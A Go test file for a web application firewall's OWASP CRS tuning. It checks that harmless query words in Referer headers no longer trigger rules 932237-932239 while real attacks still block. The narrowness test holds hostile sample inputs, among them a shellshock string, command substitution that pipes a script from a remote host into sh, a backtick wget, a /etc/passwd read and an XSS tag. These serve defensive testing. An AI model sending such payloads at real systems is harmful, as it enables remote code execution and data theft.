package main

import (
	"net/http"
	"strconv"
	"testing"
)

type headerHit struct {
	block bool
	rules []string
	vars  []string
}

func probeHeaders(t *testing.T, policy, path string, hdr map[string]string) headerHit {
	t.Helper()
	waf := cachedTestWAF(t, site{Policy: policy, Domain: crsTestHost, Mode: "block"})
	tx := waf.NewTransaction()
	defer tx.Close()
	tx.ProcessConnection("203.0.113.32", 52100, "10.0.0.2", 443)
	tx.ProcessURI(path, http.MethodGet, "HTTP/1.1")
	tx.AddRequestHeader("Host", crsTestHost)
	if _, ok := hdr["User-Agent"]; !ok {
		tx.AddRequestHeader("User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36")
	}
	tx.AddRequestHeader("Accept", "image/avif,image/webp,image/apng,image/*,*/*;q=0.8")
	tx.AddRequestHeader("Accept-Language", "id-ID,id;q=0.9,en;q=0.8")
	for k, v := range hdr {
		tx.AddRequestHeader(k, v)
	}
	var h headerHit
	if it := tx.ProcessRequestHeaders(); it != nil {
		h.block = true
	} else if it, _ := tx.ProcessRequestBody(); it != nil {
		h.block = true
	}
	for _, mr := range tx.MatchedRules() {
		if _, attack := threatOf(mr.Rule()); !attack || (mr.Message() == "" && mr.Data() == "") {
			continue
		}
		h.rules = append(h.rules, strconv.Itoa(mr.Rule().ID()))
		for _, md := range mr.MatchedDatas() {
			h.vars = append(h.vars, md.Variable().Name()+":"+md.Key())
		}
	}
	return h
}

// The Referer of every sub-request is the page URL. A query value that starts with a
// Unix command word (`id`, `ip`, `top`, `eval`...) matched CRS 932239 (PL2) and blocked
// favicon, images and /api/auth/session after the idle-timeout logout on staging
// (2026-11-28, /signin?reason=idle-timeout).
func TestRefererQueryWordsNotRCE(t *testing.T) {
	base := "https://" + crsTestHost
	referers := []string{
		base + "/signin?reason=idle-timeout",
		base + "/signin?reason=idle-timeout&callbackUrl=%2Fadmin%2Fonline-course",
		base + "/admin?lang=id",
		base + "/admin/siswa?search=Idris%20Ramadhan",
		base + "/admin/kelas?nama=IPA%202",
		base + "/kantin/produk?kategori=Top%20Up",
		base + "/admin/kuis?tab=evaluasi",
		base + "/admin/jadwal?hari=Selasa&ruang=Lab%20IPS",
	}
	for _, policy := range []string{"basic", "standard", "strict"} {
		for _, ref := range referers {
			for _, path := range []string{"/favicon.ico", "/api/auth/session"} {
				h := probeHeaders(t, policy, path, map[string]string{"Referer": ref})
				for i, r := range h.rules {
					if r == "932239" || r == "932237" || r == "932238" {
						t.Errorf("%s %s Referer %q: %s matched %s", policy, path, ref, r, h.vars[i])
					}
				}
				if policy != "strict" && h.block {
					t.Errorf("%s %s Referer %q blocked: rules %v vars %v", policy, path, ref, h.rules, h.vars)
				}
			}
		}
	}
}

// Only the Referer target left 932237-932239. Shell syntax in the Referer, and command
// words in the User-Agent, still block on the staging policy.
func TestRefererExclusionStaysNarrow(t *testing.T) {
	base := "https://" + crsTestHost
	cases := []struct {
		name string
		hdr  map[string]string
		want string
	}{
		{"UA command after separator", map[string]string{"User-Agent": "Mozilla/5.0;id"}, "932239"},
		{"UA shellshock", map[string]string{"User-Agent": "() { :; }; /bin/bash -c id"}, ""},
		{"Referer command substitution", map[string]string{"Referer": base + "/?q=$(curl http://198.51.100.7/x.sh|sh)"}, ""},
		{"Referer shell path", map[string]string{"Referer": base + "/?q=;cat /etc/passwd"}, ""},
		{"Referer backtick", map[string]string{"Referer": base + "/?q=`wget http://198.51.100.7/a`"}, ""},
		{"Referer XSS", map[string]string{"Referer": base + "/?q=<script>alert(1)</script>"}, ""},
	}
	for _, c := range cases {
		h := probeHeaders(t, "standard", "/favicon.ico", c.hdr)
		if !h.block {
			t.Errorf("%s: passed, want blocked (rules %v vars %v)", c.name, h.rules, h.vars)
			continue
		}
		if c.want != "" && !containsStr(h.rules, c.want) {
			t.Errorf("%s: matched %v, want %s", c.name, h.rules, c.want)
		}
	}
	// The exclusion is Referer-only: the same query in the request itself is still checked
	// by the whole-word 932236 variant.
	h := probeHeaders(t, "standard", "/admin?q=;id;", nil)
	if !h.block {
		t.Errorf("arg ;id; passed (rules %v)", h.rules)
	}
}

// The range form must not break sites that removed the rules (a single-id
// SecRuleUpdateTargetById on an absent rule fails the whole site compile).
func TestRefererExclusionCompilesWithoutRCERules(t *testing.T) {
	off := false
	sites := map[string]site{
		"rce off":         {Policy: "standard", Protection: protectionCfg{RCE: &off}},
		"932239 excepted": {Policy: "standard", RuleExceptions: []ruleException{{RuleID: 932239}}},
		"932237-9 except": {Policy: "strict", RuleExceptions: []ruleException{{RuleID: 932237}, {RuleID: 932238}, {RuleID: 932239}}},
	}
	for name, s := range sites {
		s.Domain, s.Mode = crsTestHost, "block"
		if _, err := compileSiteWAF(siteWAFDirectives(s, "standard", "")); err != nil {
			t.Errorf("%s: compile failed: %v", name, err)
		}
	}
}
